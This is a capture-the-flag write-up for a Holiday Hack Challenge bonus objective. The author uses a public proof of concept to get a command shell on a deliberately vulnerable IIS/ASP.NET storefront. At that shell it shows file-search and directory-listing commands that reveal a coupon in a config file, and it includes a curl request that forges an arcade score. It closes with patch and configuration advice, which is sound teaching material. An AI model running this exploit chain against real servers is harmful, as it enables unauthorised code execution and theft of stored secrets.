+++
title = 'NemetwIISt'
subtitle = 'Bonus objective · no points'
date = 2026-12-20T10:49:48+01:00
draft = false
description = 'Using the NemesIIS flaw to find and redeem the arcade coupon.'
summary = 'Legacy ASP.NET path handling let a request execute in the IIS worker. A configuration-file coupon was then validated through the real storefront, while a forged arcade score was rejected.'
tags = ['HHC2026']
categories = ['Challenge']
showTableOfContents = true
showReadingTime = true
+++

{{< katex >}}

![Jared Folkins](/characters/jaredfolkins-hhc26-v2.webp)

## Objective

| Difficulty | Description |
| ---------- | ----------- |
| N/A | Jared Folkins on the Castle Approach is eyeing a 50% off coupon at the new NemetwIISt Swirl Candy store, but nobody can beat the SantaSlayte arcade machine. Find a way to claim that 50% off coupon. |

## NPC mission statement

> Hey! Jared, from Counter Hack. Have you tried the candy at NemetwIISt? I've had four swirls. Maybe five. I lost count around the time my hat got loose.
>
> Don't mind the shrinking. It comes and goes. The label says "may cause youthfulness." I read it after.
>
> See the SantaSlayte cabinet out front? Beat it and the store hands you a 50% off coupon. Nobody's beaten it. I watched an elf try for six hours, and he walked away taller than me.
>
> I need that coupon. They sell a rocket sleigh in there, and at full price I'll be in a onesie before I can afford it.
>
> Between us, I peeked at what the store runs on. Their ASP.NET is older than I am. Well. Older than I am right now.
>
> It's a bonus round. No points, no pressure, purely for the love of candy. Go get that coupon, however you get there.
>
> You grounded a whole spaceship. I spent the week getting shorter outside a candy store. One of us had a productive holiday.
>
> Thanks for saving the sky. I'd like to grow up under it. Again.

## Solution

### Initial observations

After starting the instance, I opened the NemetwIISt storefront. The first screenshot shows the challenge instance being started. 

![Starting the challenge instance](/images/nemetwIISt-1.png)

The second shows the store's home page, including its promotional banner and the links to SantaSlayte. 

![Storefront promotion and arcade link](/images/nemetwIISt-2.png)

The third shows the arcade page where the game is presented.

![SantaSlayte arcade](/images/nemetwiist-3.png)

The storefront said a score of 100,000 points would unlock the coupon; the displayed staff record was 99,999. Jared's comment about old ASP.NET suggested a second route. I followed that lead because the objective explicitly allowed finding another way to claim the coupon.

### Investigation

#### Finding and running the NemesIIS POC

I first tried to construct the NemesIIS request manually. IIS rejected my overlong URL with HTTP 400 stating `The length of the URL for this request exceeds the configured maxUrlLength value.`

I then went pragmatic and used a public proof of concept I had found on GitHub: [luizviana/iis2shell](https://github.com/luizviana/iis2shell). The script I ran is [`iis2shell.py`](https://github.com/luizviana/iis2shell/blob/main/iis2shell.py). The repository describes it as a single Python script with no additional dependencies. Running it without `--cmd` starts an interactive prompt.

From Debian, in `/tmp/NemeTwiist/iis2shell`, I ran:

```bash
python3 iis2shell.py https://nemetwiist-4fp3mmy24c3zn.gx.holidayhackchallenge.com/

[+] RCE confirmado via x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515: NEMESIS_OK
[*] Command shell in the IIS worker process. Each command runs in a fresh cmd.exe; exit quits.
nemesiis>
```

The script constructed the exploit request and selected the WinSxS `default.aspx` path shown in its output. The README describes the chain: legacy ASP.NET path handling and cookieless-session rewriting direct the request to a language-less page; its path is incorporated into VB compilation, where the injected initializer runs before a later path error.

#### Mapping the coupon flow

With command execution confirmed, I looked at the IIS site configuration and storefront JavaScript to distinguish the arcade score endpoint from the coupon endpoint.

At the `nemesiis>` prompt, I searched the game scripts for the game-over message.

```cmd
findstr /s /i /n /c:"nemetwiist_gameover" /c:"postMessage" C:\inetpub\wwwroot\*.js

C:\inetpub\wwwroot\assets\store.js:1108:      || event.data?.type !== 'nemetwiist_gameover') return;
C:\inetpub\wwwroot\js\client.js:174:    window.parent.postMessage({ type: 'nemetwiist_gameover', score: state.sc }, '*');
```

The game sent its final score to the parent page, which posted it to `/api/redeem`. The coupon form used the separate `/redeem` endpoint. I checked how it retained the launch ID from the storefront URL and submitted it with the code.

```cmd
findstr /n /i /c:"function api" /c:"const RID" /c:"RID =" C:\inetpub\wwwroot\assets\store.js

5:  const RID = (function () {
393:  async function api(url, method = 'GET', payload) {

findstr /n /i /c:"fetch(" /c:"URLSearchParams" /c:"RID" C:\inetpub\wwwroot\assets\store.js

6:    const q = new URLSearchParams(location.search);
7:    const fromUrl = (q.get('rid') || q.get('id') || '').trim();
1029: const data = await api('/redeem', 'POST', { code, rid: RID });
```

This showed the two routes: `/api/redeem` checked game scores; `/redeem` checked coupon codes and recorded completion. As a quick check of the advertised score route, I submitted 100,000 directly:

```bash
curl -i -sS 'https://nemetwiist-wa7rql3rv2qrh.gx.holidayhackchallenge.com/api/redeem?id=fa904616-4d41-4288-bd10-07e6ca1a00d2&username=rjohnsen' \
  -H 'Content-Type: application/json' \
  --data '{"score":100000}'

{"won":false,"flagged":true,"score":100000,"needed":100000,"message":"Score rejected by anti-cheat. Nice try, elf."}
```

The IIS configuration explained why the old ASP.NET hint mattered. The relevant settings were:

```xml
<httpRuntime maxRequestLength="8192" requestPathInvalidCharacters="" />
<compilation defaultLanguage="vb" debug="false" />
```

There was no `targetFramework` value on `httpRuntime`. The configuration comments identified the legacy path handling and VB compilation as part of the NemesIIS challenge setup. The rewrite rules sent `/api/` and `/ws/` to the Kestrel application on port 5000, while `/redeem` was forwarded to a service on the Windows host.

#### Looking for the coupon

I searched the visible IIS web root for coupon and promo references:

```cmd
findstr /s /i /n /p /c:"coupon" /c:"promo" /c:"SantaSlayte" C:\inetpub\wwwroot\*.aspx C:\inetpub\wwwroot\*.config C:\inetpub\wwwroot\*.cs

C:\inetpub\wwwroot\web.config:36:             service running on the Windows HOST (which holds the coupon + turnstile secret).
```

I then listed the application's operations, server, and deployment directories:

```cmd
dir /s /b /a-d C:\app\api\ops C:\app\api\server C:\app\api\deploy

C:\app\api\ops\redeem.config.example.json
C:\app\api\server\coupon.txt
C:\app\api\deploy\site\web.config
```

The server file pointed me toward the promo archive:

```cmd
more C:\app\api\server\coupon.txt

__NO_COUPON_HERE__ the working code is hidden in the promo archive; redeem it to finish
```

I followed that lead into `C:\ProgramData\TwIISt\coupon-archive`. The archive was nested and noisy. I listed and opened files beneath several `DO_NOT_DELETE` directories. They contained many plausible strings, a CSV with expired, used, void, and inactive entries, and a log whose sample promo attempts were marked rejected. For example:

```text
CODE,DISCOUNT,EXPIRES,STATUS
MERRYXMASGOLD,50%,EXPIRED,used
NUTCRACKERSALE,50%,2026-12-31,expired
SANTA15,50%,2024-12-31,expired
```

I filtered for an active status; there were no matches.

```cmd
findstr /s /i /p /n /c:",active" /c:" active" C:\ProgramData\TwIISt\coupon-archive\*

[exit 1]
```

The recursive listing returned many marker files; these are three representative results.

```cmd
dir /s /b /a-d C:\ProgramData\TwIISt\coupon-archive\* | findstr /i "DO_NOT_DELETE"

C:\ProgramData\TwIISt\coupon-archive\node_x\data\misc\junk\tmp52\feed\__\archive\sync\DO_NOT_DELETE\cv8jlh533.bak
C:\ProgramData\TwIISt\coupon-archive\node_x\data\misc\junk\tmp52\feed\__\archive\sync\DO_NOT_DELETE\k8oi481fg.log
C:\ProgramData\TwIISt\coupon-archive\stage\DO_NOT_DELETE\otfdr_dz89dc.lst
```

The coupon candidates from these archive files did not validate.

I then inspected the operations configuration file under `C:\app\api\ops`.

```cmd
type C:\app\api\ops\redeem.config.example.json

{
  "coupon": "BLIZZARDVIP2026FK29Q7",
  "flag": "REPLACE_WITH_FLAG_FROM_CONTENT_SHEET",
  "action": "hard",
  "port": 9100
}
```

This gave me a candidate, `BLIZZARDVIP2026FK29Q7`. Since the file is named `redeem.config.example.json` and contains placeholder flag and challenge-hash values, I verified the code in the storefront.

### Final result

I repeated the coupon submission on 21 December 2026 as `reedphish` in an established Story Mode session. The live `POST /redeem` response returned `valid: true`, `discountPercent: 50` and `completed: true`; the game then displayed `objNemetwiist_completed`. This was a replay on an account that had previously finished the objective, not an independent first completion. The code came from the earlier manual write-up; the replay independently checked its current validity and the authoritative completion marker.

I added the Shattered Ice-Orb TwIISt Peppermint Bark ($54) to the bag and applied `BLIZZARDVIP2026FK29Q7`. The storefront displayed “50% OFF UNLOCKED and completion recorded at the North Pole.” It showed a $27 discount and a $27 total. That successful response is the evidence that the recovered candidate was valid.

![Coupon successfully applied](/images/nemetwIISt-5.png)

I did not beat SantaSlayte; I submitted the recovered code through the storefront's `/redeem` flow. A direct score of 100,000 sent to `/api/redeem` returned `flagged: true`, so the accepted coupon response cannot be explained by a forged arcade score. The example configuration is a weak place to keep a live coupon: its filename suggests a template, yet the turnstile accepted its value. The stronger control would be to keep redeemable codes in a protected store and never ship live values in deployment examples.

## NPC closing words

> No way. You got the coupon? Half off! That's the best news I've had since I could reach the counter.
>
> Do me a favor and tell them to patch that server. After I've bought the sleigh.
>
> You grounded a whole spaceship. I spent the week getting shorter outside a candy store. One of us had a productive holiday.
>
> Thanks for saving the sky. I'd like to grow up under it. Again.

## Customer assessment

**Finding and impact.** The challenge's legacy ASP.NET request handling allowed remote code execution in the IIS worker process. The POC confirmed execution, and commands in that worker context exposed application files, including a coupon candidate that the storefront accepted. In a comparable deployment, code execution in a web worker could expose application data and reach services available to that worker.

**Recommendation.** Apply the vendor fix for CVE-2026-142748, set `httpRuntime targetFramework` to 4.6.2 or later, remove live coupons from application examples, and rotate any codes readable by the IIS worker. In staging, replay a harmless marker request and confirm there is no code execution or new `App_Web_*.dll`. Microsoft's [mitigation guidance](https://www.microsoft.com/en-us/security/blog/2026/12/11/critical-asp-net-iis-vulnerabilities-exploitation-mitigation-microsoft-defender-guidance/) also calls for disabling legacy path handling.

**Limit.** This evidence comes from one intentionally vulnerable challenge instance. It does not establish the configuration, privileges, or reachable services of any production system. The example configuration contained placeholder flag and challenge-hash values; I did not recover or validate those values.

## Hints

- **Jared Folkins, Castle Approach:** His dialogue points to the store's old ASP.NET stack. That in-game hint is quoted above. I did not capture a separate badge-record URL for this bonus objective.
- **Discord community discussion:** Players connected NemesIIS exploitation with retrieving the coupon. This was community guidance, separate from the executed method above.
